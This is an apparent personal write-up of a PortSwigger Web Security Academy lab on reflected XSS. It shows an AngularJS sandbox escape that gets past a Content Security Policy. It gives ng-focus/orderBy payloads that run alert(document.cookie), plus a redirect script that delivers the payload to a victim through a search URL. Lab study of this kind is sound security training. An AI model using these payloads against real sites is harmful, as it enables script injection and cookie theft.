---
title: "AngularJS Sandbox Escape with CSP | PortSwigger"
description: >-
  AngularJS Sandbox Escape with CSP notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# AngularJS Sandbox Escape with CSP

### Reflected XSS with AngularJS Sandbox Escape and CSP

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-CSP" %}

Conduct a reflective cross-site scripting attack that bypasses the Content Security Policy, escapes from the AngularJS sandbox and runs `alert(document.cookie)`.

**Comments**/
The site uses a CSP policy that prevents script execution from an external domain:

```javascript
default-src 'self'; script-src 'self'; style-src 'unsafe-inline' 'self'
```

<figure><img src="../../.gitbook/assets/image (399).png" alt=""><figcaption></figcaption></figure>

By consulting the PortSwigger cheat sheet, we identify a functional AngularJS vector that forces the evaluation via a `orderBy` filter applied to the `$event.composedPath()` event.

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

<figure><img src="../../.gitbook/assets/image (400).png" alt=""><figcaption></figcaption></figure>

* To trigger an alert:

```javascript
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(1)'>
```

<figure><img src="../../.gitbook/assets/image (401).png" alt=""><figcaption></figcaption></figure>

* To display the value of `document.cookie`:

```javascript
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>
```

Example of URL built to deliver payload and force execution on victim side:

```javascript
<script>
location = 'https://0a7d008d035a764f8087997e004a0051.web-security-academy.net/?search=<input id=x+ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27>#x';
</script>
```

<figure><img src="../../.gitbook/assets/image (403).png" alt=""><figcaption></figcaption></figure>
